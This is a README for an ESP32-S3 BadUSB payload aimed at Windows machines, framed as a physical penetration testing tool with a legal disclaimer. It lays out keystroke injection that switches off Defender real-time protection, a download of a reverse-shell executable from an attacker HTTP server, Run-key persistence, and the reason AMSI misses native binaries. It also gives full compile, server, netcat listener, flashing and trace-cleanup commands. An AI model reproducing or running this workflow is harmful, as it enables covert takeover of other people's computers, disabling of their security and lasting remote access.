# ESP32BadUSB

## What it is

ESP32 S3 BadUSB payload for physical penetration testing on Windows 10/11. No SD card and no admin required. It disables Defender Real-Time Protection, drops a native Windows reverse shell (`shell2.exe`), and installs user-level reboot persistence.

## How it works

1. **Phase 1:** Enumerates as USB HID keyboard, opens `windowsdefender://threatsettings/` via `Win+R`, presses Space to disable Real-Time Protection, navigates UAC with `Alt+Tab`/arrows, closes the window.
2. **Phase 2:** Opens PowerShell, downloads `shell2.exe` from the operator HTTP server into `%APPDATA%\Microsoft\`, sets `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Update`, kills any old shell, and starts the new binary hidden.
3. **Why `.exe` instead of PowerShell:** Windows re-enables RTP on reboot and AMSI blocks `.ps1` at logon. AMSI does not scan native PE binaries, so `shell2.exe` survives reboot without admin/exclusions. It reconnects every 2 seconds and spawns a persistent hidden `cmd.exe`.

## How to make it work

1. Compile `shell.c` with your attacker IP:
   `x86_64-w64-mingw32-gcc shell.c -o shell2.exe -lws2_32 -mwindows -s`
2. Serve `shell2.exe` from the `badusb` folder:
   `cd badusb`
   `python3 -m http.server 8000`
   (`shell2.exe` must be inside the folder you run the HTTP server from, because `src/main.cpp` downloads `http://<attacker-ip>:8000/shell2.exe`.)
3. Start looping listener:
   `while true; do nc -lvnp 4444; done`
4. Replace `172.16.0.4` in `src/main.cpp` with your attacker IP.
5. Flash matching layout env:
   `pio run -e esp32s3_us -t clean && pio run -e esp32s3_us -t upload`
   (or `esp32s3_fr_legacy` / `esp32s3_fr_standard`)
   Layouts: `esp32s3_us` (QWERTY), `esp32s3_fr_legacy` (French AZERTY legacy), `esp32s3_fr_standard` (currently maps to legacy).
6. Plug ESP32 into target, don't touch keyboard/mouse, wait ~45s, watch listener. Reboot + logon reconnects in ~10–30s.
7. Cleanup on target:
   ```powershell
   Stop-Process -Name shell2,shell -Force -ErrorAction SilentlyContinue
   Remove-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'Update' -ErrorAction SilentlyContinue
   Remove-Item "$env:APPDATA\Microsoft\shell2.exe","$env:APPDATA\Microsoft\shell.exe" -Force -ErrorAction SilentlyContinue
   certutil -urlcache * delete
   ```



> **Note:** French AZERTY Standard (AFNOR NF Z71-300) is not fully working at the moment—the `esp32s3_fr_standard` environment currently maps to legacy AZERTY and may produce incorrect digits/punctuation on true AFNOR-configured machines.



## Legal Disclaimer

For authorized testing and educational use only. Only run on devices you own or have explicit written permission to test. Unauthorized use is illegal under CFAA, CMA, and equivalent laws. The author assumes no liability for misuse or damage.
